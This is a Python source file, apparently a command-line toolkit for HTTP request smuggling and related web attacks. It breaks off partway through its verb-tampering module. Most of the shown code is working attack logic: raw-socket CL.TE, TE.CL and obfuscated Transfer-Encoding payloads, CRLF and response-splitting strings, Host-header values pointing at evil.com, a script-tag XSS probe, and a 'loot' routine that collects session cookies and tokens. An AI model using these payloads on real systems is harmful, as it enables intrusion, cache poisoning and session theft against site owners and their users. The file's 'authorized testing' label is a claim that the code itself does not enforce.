#!/usr/bin/env python3
"""
HTTP Request Smuggling / Desync Attack Toolkit v1.0
For authorized security testing only.

Modules:
  1. smuggle       — HTTP request smuggling detection (CL.TE, TE.CL, TE.TE)
  2. methodoverride — HTTP method override/tunneling via headers & params
  3. headinject    — HTTP header injection / CRLF injection
  4. verb          — HTTP verb tampering & method-based auth bypass
  5. hop           — Hop-by-hop header abuse for proxy manipulation
  6. normalize     — URL/path normalization & parser differential attacks
  7. cachepois     — HTTP cache poisoning & web cache deception

Usage:
  python3 http_bypass.py smuggle --url http://target.com/
  python3 http_bypass.py methodoverride --url http://target.com/admin --method DELETE
  python3 http_bypass.py headinject --url http://target.com/redirect?url=test
  python3 http_bypass.py verb --url http://target.com/admin
  python3 http_bypass.py hop --url http://target.com/api/me --cookies "session=abc"
  python3 http_bypass.py normalize --url http://target.com/admin
  python3 http_bypass.py cachepois --url http://target.com/ --poison-header "X-Forwarded-Host: evil.com"
"""

import argparse
import sys
import json
import time
import re
import socket
import ssl
import hashlib
import copy
from typing import Optional, List, Dict, Any, Tuple
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, quote

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    print("[!] requests not installed. Run: pip3 install requests --break-system-packages")
    sys.exit(1)

# ──────────────────────────────────────────────
# Colors
# ──────────────────────────────────────────────
class C:
    R = "\033[91m"
    G = "\033[92m"
    Y = "\033[93m"
    B = "\033[94m"
    M = "\033[95m"
    W = "\033[97m"
    D = "\033[90m"
    X = "\033[0m"

BANNER = f"""
{C.M}╔══════════════════════════════════════════════╗
║  HTTP Smuggling / Desync Toolkit v1.0        ║
║  For authorized testing only                 ║
╚══════════════════════════════════════════════╝{C.X}
"""


# ──────────────────────────────────────────────
# Helper functions
# ──────────────────────────────────────────────

def build_session(cookies=None, headers=None, proxy=None):
    s = requests.Session()
    retry = Retry(total=2, backoff_factor=0.3, status_forcelist=[502, 503])
    adapter = HTTPAdapter(max_retries=retry)
    s.mount("http://", adapter)
    s.mount("https://", adapter)
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Accept": "text/html, application/json, */*",
        "Accept-Language": "en-US,en;q=0.9",
    })
    if headers:
        s.headers.update(headers)
    if cookies:
        s.cookies.update(cookies)
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def parse_cookies(cookie_str):
    if not cookie_str:
        return {}
    cookies = {}
    for pair in cookie_str.split(";"):
        pair = pair.strip()
        if "=" in pair:
            k, v = pair.split("=", 1)
            cookies[k.strip()] = v.strip()
    return cookies


def parse_headers(header_list):
    if not header_list:
        return {}
    headers = {}
    for h in header_list:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    return headers


def detect_success(resp, success_text=None, fail_text=None):
    """Heuristic success detection."""
    if success_text and success_text.lower() in resp.text.lower():
        return True
    if fail_text and fail_text.lower() in resp.text.lower():
        return False
    if resp.status_code in (301, 302, 303) and resp.headers.get("Location"):
        loc = resp.headers["Location"].lower()
        if any(w in loc for w in ["dashboard", "home", "account", "profile", "welcome"]):
            return True
    body = resp.text.lower()
    fail_indicators = ["invalid", "unauthorized", "forbidden", "denied",
                       "error", "not found", "bad request", "expired"]
    if any(f in body for f in fail_indicators):
        return False
    success_indicators = ["success", "welcome", "authenticated", "logged in",
                          "dashboard", "data", "result"]
    if resp.status_code in (200, 201) and any(s in body for s in success_indicators):
        return True
    if resp.status_code in (200, 201, 204):
        return True
    if resp.status_code in (401, 403):
        return False
    return None


def extract_cookies(resp):
    """Extract cookies/tokens from Set-Cookie headers AND JSON body."""
    loot = {}
    try:
        raw_cookies = resp.raw.headers.getlist("Set-Cookie") if hasattr(resp.raw.headers, 'getlist') else []
    except Exception:
        raw_cookies = []
    if not raw_cookies and resp.headers.get("Set-Cookie"):
        raw_cookies = [resp.headers.get("Set-Cookie")]
    for cookie_header in raw_cookies:
        parts = cookie_header.split(";")[0]
        if "=" in parts:
            k, v = parts.split("=", 1)
            loot[k.strip()] = v.strip()
    for k, v in resp.cookies.items():
        loot[k] = v
    try:
        data = resp.json() if isinstance(resp.text, str) and resp.text.strip() else {}
        if isinstance(data, dict):
            token_keys = ["token", "access_token", "auth_token", "session_token",
                          "jwt", "bearer", "refresh_token", "id_token", "csrf",
                          "session_id", "sid", "api_key"]
            for key, value in data.items():
                if key.lower() in token_keys and isinstance(value, str):
                    loot[key] = value
    except (json.JSONDecodeError, ValueError, AttributeError):
        pass
    return loot


def print_loot(loot, label="CAPTURED"):
    """Print extracted cookies/tokens in a copyable format."""
    if not loot:
        return
    print(f"\n{C.G}[+] ====== {label} -- COOKIES & TOKENS ======{C.X}")
    for k, v in loot.items():
        print(f"{C.G}    {k}={v}{C.X}")
    cookie_str = "; ".join(f"{k}={v}" for k, v in loot.items())
    print(f"\n{C.G}[+] Cookie header (copy-paste):{C.X}")
    print(f"{C.G}    {cookie_str}{C.X}")


def save_output(data, output_path):
    if not output_path:
        return
    try:
        with open(output_path, "w") as f:
            json.dump(data, f, indent=2, default=str)
        print(f"\n{C.G}[+] Results saved to {output_path}{C.X}")
    except Exception as e:
        print(f"\n{C.R}[!] Failed to save output: {e}{C.X}")


def severity_color(sev):
    """Return color code for severity."""
    sev = sev.upper()
    if sev == "CRITICAL":
        return C.R
    elif sev == "HIGH":
        return C.R
    elif sev == "MEDIUM":
        return C.Y
    elif sev == "LOW":
        return C.B
    else:
        return C.D


def print_finding(title, severity, details, verbose=False):
    """Print a formatted finding with severity."""
    sc = severity_color(severity)
    print(f"\n{sc}[{severity.upper()}] {title}{C.X}")
    if isinstance(details, dict):
        for k, v in details.items():
            if verbose or k != "raw_response":
                print(f"  {C.W}{k}:{C.X} {v}")
    elif isinstance(details, str):
        print(f"  {C.W}{details}{C.X}")


def raw_http_request(host, port, payload, use_ssl=False, timeout=10):
    """Send a raw HTTP request via socket. Returns (response_bytes, elapsed_seconds)."""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        if use_ssl:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)
        sock.connect((host, port))
        start = time.time()
        if isinstance(payload, str):
            payload = payload.encode("latin-1")
        sock.sendall(payload)
        response = b""
        while True:
            try:
                chunk = sock.recv(4096)
                if not chunk:
                    break
                response += chunk
            except socket.timeout:
                break
        elapsed = time.time() - start
        sock.close()
        return response, elapsed
    except Exception as e:
        return str(e).encode(), -1


def parse_url(url):
    """Parse URL into (scheme, host, port, path)."""
    parsed = urlparse(url)
    scheme = parsed.scheme or "http"
    host = parsed.hostname or "localhost"
    if parsed.port:
        port = parsed.port
    else:
        port = 443 if scheme == "https" else 80
    path = parsed.path or "/"
    if parsed.query:
        path += "?" + parsed.query
    return scheme, host, port, path


# ======================================================================
# MODULE 1: HTTP Request Smuggling (smuggle)
# ======================================================================

def mod_smuggle(args):
    """Test for HTTP request smuggling (CL.TE, TE.CL, TE.TE)."""
    print(f"\n{C.B}[*] Module: HTTP Request Smuggling Detection{C.X}")
    print(f"{C.B}[*] Target: {args.url}{C.X}")

    scheme, host, port, path = parse_url(args.url)
    use_ssl = scheme == "https"
    host_header = f"{host}:{port}" if port not in (80, 443) else host
    findings = []

    # Also test with requests to get a baseline
    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.headers),
        proxy=args.proxy
    )

    print(f"\n{C.Y}[*] Getting baseline response...{C.X}")
    try:
        baseline = session.get(args.url, timeout=args.timeout)
        baseline_status = baseline.status_code
        baseline_length = len(baseline.text)
        print(f"  Baseline: HTTP {baseline_status}, {baseline_length} bytes")
        loot = extract_cookies(baseline)
        print_loot(loot)
    except Exception as e:
        print(f"  {C.R}Baseline request failed: {e}{C.X}")
        baseline_status = 0
        baseline_length = 0

    # ── Test 1: CL.TE Smuggling ──
    print(f"\n{C.Y}[*] Test 1: CL.TE Smuggling{C.X}")
    print(f"  {C.D}Frontend uses Content-Length, Backend uses Transfer-Encoding{C.X}")

    # Normal CL.TE probe - the smuggled prefix is a partial request
    smuggled_body = "0\r\n\r\nGET /404_smuggle_clte HTTP/1.1\r\nHost: {}\r\n\r\n".format(host_header)
    # CL is set to a small value (body up to first chunk terminator), but TE will read chunked
    clte_payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 4\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"1\r\n"
        f"Z\r\n"
        f"0\r\n"
        f"\r\n"
    )

    resp1, t1 = raw_http_request(host, port, clte_payload, use_ssl, timeout=args.timeout)

    # Send a timing-based probe: if CL.TE works, second request should see smuggled content
    clte_timing_payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 6\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n"
        f"\r\n"
        f"X"
    )

    resp2, t2 = raw_http_request(host, port, clte_timing_payload, use_ssl, timeout=5)

    if args.verbose:
        print(f"  {C.D}Response 1 ({len(resp1)} bytes, {t1:.2f}s): {resp1[:200]}{C.X}")
        print(f"  {C.D}Response 2 ({len(resp2)} bytes, {t2:.2f}s): {resp2[:200]}{C.X}")

    # Detect: timing differences suggest smuggling
    clte_detected = False
    if t2 >= 4.0 and t1 < 2.0:
        clte_detected = True
        finding = {
            "type": "CL.TE",
            "severity": "CRITICAL",
            "evidence": f"Timing differential: normal={t1:.2f}s, probe={t2:.2f}s",
            "description": "Backend appears to use Transfer-Encoding while frontend uses Content-Length"
        }
        findings.append(finding)
        print_finding("CL.TE Smuggling Detected!", "CRITICAL", finding, args.verbose)
    elif b"HTTP/1.1 400" in resp1 or b"HTTP/1.0 400" in resp1:
        print(f"  {C.Y}[~] Server rejected ambiguous CL+TE (400 Bad Request) - good defense{C.X}")
    else:
        # Check for response anomalies
        if resp1 and resp2:
            status1 = resp1.split(b"\r\n")[0] if b"\r\n" in resp1 else resp1[:50]
            status2 = resp2.split(b"\r\n")[0] if b"\r\n" in resp2 else resp2[:50]
            if status1 != status2:
                clte_detected = True
                finding = {
                    "type": "CL.TE",
                    "severity": "HIGH",
                    "evidence": f"Response anomaly: first={status1}, second={status2}",
                    "description": "Different responses for ambiguous CL.TE requests"
                }
                findings.append(finding)
                print_finding("CL.TE Possible Desync", "HIGH", finding, args.verbose)
            else:
                print(f"  {C.D}[-] No CL.TE desync detected{C.X}")
        else:
            print(f"  {C.D}[-] No CL.TE desync detected{C.X}")

    # ── Test 2: TE.CL Smuggling ──
    print(f"\n{C.Y}[*] Test 2: TE.CL Smuggling{C.X}")
    print(f"  {C.D}Frontend uses Transfer-Encoding, Backend uses Content-Length{C.X}")

    tecl_payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 3\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"8\r\n"
        f"SMUGGLED\r\n"
        f"0\r\n"
        f"\r\n"
    )

    resp3, t3 = raw_http_request(host, port, tecl_payload, use_ssl, timeout=args.timeout)

    # Timing probe for TE.CL
    tecl_timing_payload = (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host_header}\r\n"
        f"Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: 100\r\n"
        f"Transfer-Encoding: chunked\r\n"
        f"\r\n"
        f"0\r\n"
        f"\r\n"
    )

    resp4, t4 = raw_http_request(host, port, tecl_timing_payload, use_ssl, timeout=5)

    if args.verbose:
        print(f"  {C.D}Response 3 ({len(resp3)} bytes, {t3:.2f}s): {resp3[:200]}{C.X}")
        print(f"  {C.D}Response 4 ({len(resp4)} bytes, {t4:.2f}s): {resp4[:200]}{C.X}")

    tecl_detected = False
    if t4 >= 4.0 and t3 < 2.0:
        tecl_detected = True
        finding = {
            "type": "TE.CL",
            "severity": "CRITICAL",
            "evidence": f"Timing differential: normal={t3:.2f}s, probe={t4:.2f}s",
            "description": "Frontend appears to use Transfer-Encoding while backend uses Content-Length"
        }
        findings.append(finding)
        print_finding("TE.CL Smuggling Detected!", "CRITICAL", finding, args.verbose)
    elif b"SMUGGLED" in resp3:
        tecl_detected = True
        finding = {
            "type": "TE.CL",
            "severity": "HIGH",
            "evidence": "Server processed smuggled content in chunked body",
            "description": "Backend read past chunk boundary using Content-Length"
        }
        findings.append(finding)
        print_finding("TE.CL Content Leak", "HIGH", finding, args.verbose)
    else:
        if resp3 and resp4:
            status3 = resp3.split(b"\r\n")[0] if b"\r\n" in resp3 else resp3[:50]
            status4 = resp4.split(b"\r\n")[0] if b"\r\n" in resp4 else resp4[:50]
            if status3 != status4:
                finding = {
                    "type": "TE.CL",
                    "severity": "MEDIUM",
                    "evidence": f"Response anomaly: first={status3}, second={status4}",
                    "description": "Different responses suggest possible TE.CL misinterpretation"
                }
                findings.append(finding)
                print_finding("TE.CL Possible Desync", "MEDIUM", finding, args.verbose)
            else:
                print(f"  {C.D}[-] No TE.CL desync detected{C.X}")
        else:
            print(f"  {C.D}[-] No TE.CL desync detected{C.X}")

    # ── Test 3: TE.TE Obfuscation ──
    print(f"\n{C.Y}[*] Test 3: TE.TE Transfer-Encoding Obfuscation{C.X}")
    print(f"  {C.D}Testing obfuscated Transfer-Encoding headers to cause disagreement{C.X}")

    te_variants = [
        "Transfer-Encoding: chunked",
        "Transfer-Encoding : chunked",
        "Transfer-Encoding: chunked\r\nTransfer-Encoding: x",
        "Transfer-Encoding: x\r\nTransfer-Encoding: chunked",
        "Transfer-Encoding:\tchunked",
        "Transfer-encoding: chunked",
        "Transfer-Encoding: chunked\r\nTransfer-encoding: x",
        " Transfer-Encoding: chunked",
        "Transfer-Encoding: CHUNKED",
    ]

    te_results = []
    for i, te_header in enumerate(te_variants):
        te_payload = (
            f"POST {path} HTTP/1.1\r\n"
            f"Host: {host_header}\r\n"
            f"Content-Type: application/x-www-form-urlencoded\r\n"
            f"Content-Length: 5\r\n"
            f"{te_header}\r\n"
            f"\r\n"
            f"0\r\n"
            f"\r\n"
        )

        resp_te, t_te = raw_http_request(host, port, te_payload, use_ssl, timeout=args.timeout)
        status_line = resp_te.split(b"\r\n")[0].decode("latin-1", errors="replace") if resp_te and b"\r\n" in resp_te else "NO RESPONSE"
        te_results.append((te_header.split("\r\n")[0], status_line, t_te))

        if args.verbose:
            print(f"  {C.D}Variant {i+1}: {te_header.split(chr(13))[0]} -> {status_line} ({t_te:.2f}s){C.X}")

    # Check for inconsistencies
    statuses = set(r[1] for r in te_results)
    if len(statuses) > 1:
        finding = {
            "type": "TE.TE",
            "severity": "HIGH",
            "evidence": f"TE header variants produced {len(statuses)} different responses: {statuses}",
            "description": "Server handles Transfer-Encoding header variants inconsistently - potential desync",
            "variants": [(r[0], r[1]) for r in te_results]
        }
        findings.append(finding)
        print_finding("TE.TE Obfuscation Inconsistency", "HIGH", finding, args.verbose)
    else:
        print(f"  {C.D}[-] All TE variants returned consistent responses{C.X}")

    # ── Summary ──
    print(f"\n{C.M}{'='*50}{C.X}")
    print(f"{C.M}  Smuggling Detection Summary{C.X}")
    print(f"{C.M}{'='*50}{C.X}")
    if findings:
        for f in findings:
            sc = severity_color(f["severity"])
            print(f"  {sc}[{f['severity']}] {f['type']}: {f.get('description','')}{C.X}")
    else:
        print(f"  {C.G}No request smuggling vulnerabilities detected.{C.X}")

    result = {"module": "smuggle", "target": args.url, "findings": findings}
    save_output(result, args.output)
    return findings


# ======================================================================
# MODULE 2: HTTP Method Override (methodoverride)
# ======================================================================

def mod_methodoverride(args):
    """Test HTTP method override/tunneling techniques."""
    print(f"\n{C.B}[*] Module: HTTP Method Override / Tunneling{C.X}")
    print(f"{C.B}[*] Target: {args.url}{C.X}")
    print(f"{C.B}[*] Target Method: {args.method}{C.X}")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.headers),
        proxy=args.proxy
    )
    findings = []

    # Get baseline with original method
    print(f"\n{C.Y}[*] Getting baseline responses...{C.X}")
    try:
        baseline_get = session.get(args.url, timeout=args.timeout)
        print(f"  GET baseline: HTTP {baseline_get.status_code}")
        loot = extract_cookies(baseline_get)
        print_loot(loot)
    except Exception as e:
        print(f"  {C.R}GET baseline failed: {e}{C.X}")
        baseline_get = None

    try:
        baseline_target = session.request(args.method, args.url, timeout=args.timeout)
        print(f"  {args.method} baseline: HTTP {baseline_target.status_code}")
    except Exception as e:
        print(f"  {C.R}{args.method} baseline failed: {e}{C.X}")
        baseline_target = None

    # ── Header-based overrides ──
    print(f"\n{C.Y}[*] Testing header-based method overrides...{C.X}")
    override_headers = [
        "X-HTTP-Method-Override",
        "X-HTTP-Method",
        "X-Method-Override",
        "X-HTTP-Method-Override",
        "X-Original-Method",
        "X-Original-HTTP-Method",
        "X-Tunneled-Method",
        "X-Override-Method",
    ]

    for header_name in override_headers:
        try:
            resp = session.get(
                args.url,
                headers={header_name: args.method},
                timeout=args.timeout
            )
            loot = extract_cookies(resp)
            print_loot(loot)

            # Compare to baseline GET
            got_different = False
            if baseline_get and resp.status_code != baseline_get.status_code:
                got_different = True
            if baseline_target and resp.status_code == baseline_target.status_code and baseline_get and resp.status_code != baseline_get.status_code:
                got_different = True

            if got_different:
                sev = "HIGH" if resp.status_code in (200, 201, 204) else "MEDIUM"
                finding = {
                    "type": "method_override",
                    "header": header_name,
                    "severity": sev,
                    "evidence": f"GET + {header_name}: {args.method} -> HTTP {resp.status_code} (GET baseline: {baseline_get.status_code if baseline_get else 'N/A'})",
                    "description": f"Method override via {header_name} header changes server behavior"
                }
                findings.append(finding)
                print_finding(f"Method Override via {header_name}", sev, finding, args.verbose)
            else:
                if args.verbose:
                    print(f"  {C.D}[-] {header_name}: {args.method} -> HTTP {resp.status_code} (no change){C.X}")

        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {header_name} failed: {e}{C.X}")

    # ── _method in query string ──
    print(f"\n{C.Y}[*] Testing _method parameter in query string...{C.X}")
    parsed = urlparse(args.url)
    params = parse_qs(parsed.query)
    for param_name in ["_method", "method", "_METHOD", "http_method", "httpmethod"]:
        test_params = dict(params)
        test_params[param_name] = [args.method]
        test_query = urlencode(test_params, doseq=True)
        test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{test_query}"
        try:
            resp = session.get(test_url, timeout=args.timeout)
            loot = extract_cookies(resp)
            print_loot(loot)

            got_different = False
            if baseline_get and resp.status_code != baseline_get.status_code:
                got_different = True

            if got_different:
                sev = "HIGH" if resp.status_code in (200, 201, 204) else "MEDIUM"
                finding = {
                    "type": "method_param_query",
                    "param": param_name,
                    "severity": sev,
                    "evidence": f"GET ?{param_name}={args.method} -> HTTP {resp.status_code}",
                    "description": f"Method override via query param {param_name}"
                }
                findings.append(finding)
                print_finding(f"Method Override via ?{param_name}", sev, finding, args.verbose)
            else:
                if args.verbose:
                    print(f"  {C.D}[-] ?{param_name}={args.method} -> HTTP {resp.status_code} (no change){C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] ?{param_name} failed: {e}{C.X}")

    # ── _method in POST body ──
    print(f"\n{C.Y}[*] Testing _method parameter in POST body...{C.X}")
    for param_name in ["_method", "method", "_METHOD"]:
        try:
            resp = session.post(
                args.url,
                data={param_name: args.method},
                timeout=args.timeout
            )
            loot = extract_cookies(resp)
            print_loot(loot)

            got_different = False
            if baseline_get and resp.status_code != baseline_get.status_code:
                got_different = True
            if baseline_target and resp.status_code == baseline_target.status_code and baseline_get and resp.status_code != baseline_get.status_code:
                got_different = True

            if got_different:
                sev = "HIGH" if resp.status_code in (200, 201, 204) else "MEDIUM"
                finding = {
                    "type": "method_param_body",
                    "param": param_name,
                    "severity": sev,
                    "evidence": f"POST body {param_name}={args.method} -> HTTP {resp.status_code}",
                    "description": f"Method override via POST body param {param_name}"
                }
                findings.append(finding)
                print_finding(f"Method Override via POST body {param_name}", sev, finding, args.verbose)
            else:
                if args.verbose:
                    print(f"  {C.D}[-] POST body {param_name}={args.method} -> HTTP {resp.status_code} (no change){C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] POST body {param_name} failed: {e}{C.X}")

    # ── OPTIONS / TRACE info disclosure ──
    print(f"\n{C.Y}[*] Testing OPTIONS and TRACE for info disclosure...{C.X}")
    for method in ["OPTIONS", "TRACE"]:
        try:
            resp = session.request(method, args.url, timeout=args.timeout)
            allow = resp.headers.get("Allow", "")
            if method == "OPTIONS" and allow:
                finding = {
                    "type": "info_disclosure",
                    "method": "OPTIONS",
                    "severity": "LOW",
                    "evidence": f"Allow: {allow}",
                    "description": "OPTIONS reveals allowed methods"
                }
                findings.append(finding)
                print_finding("OPTIONS Method Discovery", "LOW", finding, args.verbose)
            if method == "TRACE" and resp.status_code == 200:
                finding = {
                    "type": "trace_enabled",
                    "method": "TRACE",
                    "severity": "MEDIUM",
                    "evidence": f"TRACE returned HTTP {resp.status_code}, body: {resp.text[:200]}",
                    "description": "TRACE method enabled - potential XST (Cross-Site Tracing)"
                }
                findings.append(finding)
                print_finding("TRACE Method Enabled (XST)", "MEDIUM", finding, args.verbose)
        except Exception as e:
            if args.verbose:
                print(f"  {C.D}[!] {method} failed: {e}{C.X}")

    # ── Summary ──
    print(f"\n{C.M}{'='*50}{C.X}")
    print(f"{C.M}  Method Override Summary{C.X}")
    print(f"{C.M}{'='*50}{C.X}")
    if findings:
        for f in findings:
            sc = severity_color(f["severity"])
            print(f"  {sc}[{f['severity']}] {f['type']}: {f.get('evidence','')}{C.X}")
    else:
        print(f"  {C.G}No method override vulnerabilities detected.{C.X}")

    result = {"module": "methodoverride", "target": args.url, "findings": findings}
    save_output(result, args.output)
    return findings


# ======================================================================
# MODULE 3: Header Injection / CRLF Injection (headinject)
# ======================================================================

def mod_headinject(args):
    """Test for HTTP header injection and CRLF injection."""
    print(f"\n{C.B}[*] Module: HTTP Header Injection / CRLF Injection{C.X}")
    print(f"{C.B}[*] Target: {args.url}{C.X}")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.headers),
        proxy=args.proxy
    )
    findings = []

    scheme, host, port, path = parse_url(args.url)
    use_ssl = scheme == "https"
    host_header = f"{host}:{port}" if port not in (80, 443) else host

    # ── CRLF payloads ──
    print(f"\n{C.Y}[*] Testing CRLF injection payloads...{C.X}")

    crlf_payloads = [
        ("%0d%0aX-Injected: true", "X-Injected", "URL-encoded CRLF"),
        ("%0d%0a%0d%0a<html>CRLF_SPLIT</html>", "CRLF_SPLIT", "Response splitting"),
        ("%0aX-Injected: true", "X-Injected", "LF-only injection"),
        ("%0d%0aSet-Cookie: crlf=injected", "crlf=injected", "Cookie injection via CRLF"),
        ("%E5%98%8A%E5%98%8DX-Injected: true", "X-Injected", "Unicode CRLF (UTF-8)"),
        ("%0d%0aContent-Length: 0%0d%0a%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0a%0d%0aSMUGGLED", "SMUGGLED", "Full response splitting"),
    ]

    # Test in query parameters
    parsed = urlparse(args.url)
    params = parse_qs(parsed.query)
    param_names = list(params.keys()) if params else ["url", "redirect", "next", "page"]

    for param_name in param_names[:5]:
        for payload, indicator, desc in crlf_payloads:
            test_params = dict(params)
            test_params[param_name] = [f"test{payload}"]
            test_query = urlencode(test_params, doseq=True)
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{test_query}"

            try:
                resp = session.get(test_url, timeout=args.timeout, allow_redirects=False)
                loot = extract_cookies(resp)
                print_loot(loot)

                # Check response headers for injection
                injected = False
                for hdr_name, hdr_val in resp.headers.items():
                    if "x-injected" in hdr_name.lower() or indicator.lower() in hdr_val.lower():
                        injected = True
                        break

                # Check for Set-Cookie injection
                if "crlf=injected" in str(resp.headers):
                    injected = True

                # Check response body for splitting
                if indicator in resp.text:
                    injected = True

                if injected:
                    sev = "CRITICAL" if "splitting" in desc.lower() else "HIGH"
                    finding = {
                        "type": "crlf_injection",
                        "param": param_name,
                        "payload": payload,
                        "severity": sev,
                        "evidence": f"Injected header/content detected via {desc}",
                        "description": f"CRLF injection in param '{param_name}': {desc}"
                    }
                    findings.append(finding)
                    print_finding(f"CRLF Injection via ?{param_name}", sev, finding, args.verbose)
                else:
                    if args.verbose:
                        print(f"  {C.D}[-] {param_name} + {desc}: not reflected{C.X}")
            except Exception as e:
                if args.verbose:
                    print(f"  {C.R}[!] Error testing {param_name}: {e}{C.X}")

    # ── Raw socket CRLF tests ──
    print(f"\n{C.Y}[*] Testing CRLF via raw socket...{C.X}")
    raw_crlf_payloads = [
        (f"GET {path}?test=x%0d%0aX-Injected:%20true HTTP/1.1\r\nHost: {host_header}\r\n\r\n",
         "X-Injected", "URL-encoded CRLF in path"),
        (f"GET {path} HTTP/1.1\r\nHost: {host_header}\r\nX-Custom: test\r\nInjected: true\r\n\r\n",
         "Injected", "Extra header via raw socket"),
    ]

    for raw_payload, indicator, desc in raw_crlf_payloads:
        resp_bytes, elapsed = raw_http_request(host, port, raw_payload, use_ssl, timeout=args.timeout)
        resp_str = resp_bytes.decode("latin-1", errors="replace")
        if indicator.lower() in resp_str.lower() and "injected: true" in resp_str.lower():
            finding = {
                "type": "raw_crlf",
                "severity": "HIGH",
                "evidence": f"Raw socket {desc} - indicator found in response",
                "description": desc
            }
            findings.append(finding)
            print_finding(f"Raw CRLF: {desc}", "HIGH", finding, args.verbose)
        elif args.verbose:
            print(f"  {C.D}[-] Raw {desc}: not reflected{C.X}")

    # ── Host header injection ──
    print(f"\n{C.Y}[*] Testing Host header injection...{C.X}")
    host_payloads = [
        ("evil.com", "Host header override"),
        (f"{host_header}\r\nX-Injected: true", "Host + CRLF injection"),
        (f"{host_header}@evil.com", "Host with @ confusion"),
        ("evil.com:80", "Host port confusion"),
    ]

    for host_val, desc in host_payloads:
        raw_payload = (
            f"GET {path} HTTP/1.1\r\n"
            f"Host: {host_val}\r\n"
            f"\r\n"
        )
        resp_bytes, elapsed = raw_http_request(host, port, raw_payload, use_ssl, timeout=args.timeout)
        resp_str = resp_bytes.decode("latin-1", errors="replace")

        if "evil.com" in resp_str:
            finding = {
                "type": "host_injection",
                "severity": "HIGH",
                "evidence": f"Host value 'evil.com' reflected in response body/headers",
                "description": f"Host header injection: {desc}"
            }
            findings.append(finding)
            print_finding(f"Host Header Injection: {desc}", "HIGH", finding, args.verbose)
        elif args.verbose:
            print(f"  {C.D}[-] {desc}: host not reflected{C.X}")

    # ── Header-based XSS via reflection ──
    print(f"\n{C.Y}[*] Testing header reflection (XSS vectors)...{C.X}")
    xss_payload = "<script>alert(1)</script>"
    reflection_headers = [
        "X-Forwarded-Host",
        "X-Forwarded-For",
        "X-Original-URL",
        "Referer",
        "X-Custom-Header",
    ]

    for hdr in reflection_headers:
        try:
            resp = session.get(
                args.url,
                headers={hdr: xss_payload},
                timeout=args.timeout
            )
            if xss_payload in resp.text:
                finding = {
                    "type": "header_xss",
                    "header": hdr,
                    "severity": "HIGH",
                    "evidence": f"XSS payload reflected in response via {hdr} header",
                    "description": f"Unescaped header reflection: {hdr}"
                }
                findings.append(finding)
                print_finding(f"Header XSS via {hdr}", "HIGH", finding, args.verbose)
            elif args.verbose:
                print(f"  {C.D}[-] {hdr}: not reflected{C.X}")
        except Exception as e:
            if args.verbose:
                print(f"  {C.R}[!] {hdr} failed: {e}{C.X}")

    # ── Summary ──
    print(f"\n{C.M}{'='*50}{C.X}")
    print(f"{C.M}  Header Injection Summary{C.X}")
    print(f"{C.M}{'='*50}{C.X}")
    if findings:
        for f in findings:
            sc = severity_color(f["severity"])
            print(f"  {sc}[{f['severity']}] {f['type']}: {f.get('description','')}{C.X}")
    else:
        print(f"  {C.G}No header injection vulnerabilities detected.{C.X}")

    result = {"module": "headinject", "target": args.url, "findings": findings}
    save_output(result, args.output)
    return findings


# ======================================================================
# MODULE 4: HTTP Verb Tampering (verb)
# ======================================================================

def mod_verb(args):
    """Test HTTP verb tampering and method-based auth bypass."""
    print(f"\n{C.B}[*] Module: HTTP Verb Tampering{C.X}")
    print(f"{C.B}[*] Target: {args.url}{C.X}")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.headers),
        proxy=args.proxy
    )
    findings = []

    http_methods = [
        "GET", "POST", "PUT", "DELETE", "PATCH", "HEAD",
        "OPTIONS", "TRACE", "CONNECT",
        "PROPFIND", "MKCOL", "COPY", "MOVE", "LOCK", "UNLOCK",
        "PURGE", "LINK", "UNLINK",
    ]

    if args.add_methods:
        http_methods.extend(args.add_methods)

    # Deduplicate
    http_methods = list(dict.fromkeys(http_methods))

    # Get baseline (typically GET)
    print(f"\n{C.Y}[*] Getting baseline (GET)...{C.X}")
    try:
        baseline = session.get(args.url, timeout=args.timeout)
        baseline_status = baseline.status_code
        baseline_len = len(baseline.text)
        print(f"  GET: HTTP {baseline_status}, {baseline_len} bytes")
        loot = extract_cookies(baseline)
        print_loot(loot)
    except Exception as e:
        print(f"  {C.R}GET baseline failed: {e}{C.X}")
        baseline_status = 0
        baseline_len = 0

    print(f"\n{C.Y}[*] Testing {len(http_methods)} HTTP methods...{C.X}")
    results_table = []

    for method in http_methods:
        try:
            if method == "CONNECT":
                # CONNECT is special, most servers reject it
                scheme, mhost, mport, mpath = parse_url(args.url)
